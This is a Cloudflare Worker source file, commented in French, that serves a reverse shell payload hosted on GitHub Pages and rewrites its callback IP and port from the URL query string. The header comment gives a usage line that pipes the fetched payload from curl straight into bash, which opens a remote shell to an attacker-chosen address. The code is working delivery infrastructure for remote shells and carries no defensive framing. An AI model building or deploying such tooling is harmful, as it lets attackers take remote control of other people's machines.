// Cloudflare Worker — route: axolol.fr/r*
//
// Sert le payload reverse shell statique /r (hébergé sur GitHub Pages),
// en injectant ip[:port] depuis la query string :
//   /r                          -> payload standard (default 127.0.0.1:4444)
//   /r?192.168.1.100            -> payload pré-configuré 192.168.1.100:4444
//   /r?192.168.1.100:4444       -> payload pré-configuré ip:port
//   /r/  et  /r/?...            -> idem (301 GitHub Pages impossible sur
//                                  un fichier : le Worker répond pour les deux)
//
// Usage : curl -sL axolol.fr/r?1.2.3.4:4444 | bash
// L'argument reste prioritaire : bash -s 1.2.3.4:9999 écrase la query.

const PAYLOAD_PATH = "/r";
// Origine unique = www : GitHub Pages ne sert que www.axolol.fr et renvoie
// une 301 SANS query string pour toute autre URL (donc l'apex). Passer par
// www dans le sous-fetch évite la redirection et garde la query du client.
const ORIGIN = "https://www.axolol.fr";
const DEFAULT_TARGET = "A=${1:-127.0.0.1}";

function parseTarget(search) {
    const m = search.match(/^\?(\d{1,3}(?:\.\d{1,3}){3})(?::(\d{1,5}))?$/);
    if (!m) return null;
    const octets = m[1].split(".").map(Number);
    const port = m[2] !== undefined ? Number(m[2]) : 4444;
    if (octets.some((o) => o > 255) || port < 1 || port > 65535) return null;
    return `${m[1]}:${port}`;
}

export default {
    async fetch(request) {
        const url = new URL(request.url);
        if (url.pathname !== PAYLOAD_PATH && url.pathname !== PAYLOAD_PATH + "/") {
            return fetch(request);
        }

        // Sous-requête vers la même route : Cloudflare ne ré-exécute pas ce
        // Worker (pas de boucle), elle part directement vers l'origine.
        const origin = await fetch(new Request(new URL(PAYLOAD_PATH, ORIGIN), request));
        if (!origin.ok) return origin;

        const target = parseTarget(url.search);
        if (!target) return origin;

        const body = (await origin.text()).replace(DEFAULT_TARGET, () => `A=\${1:-${target}}`);
        return new Response(body, {
            status: 200,
            headers: new Headers(origin.headers),
        });
    },
};
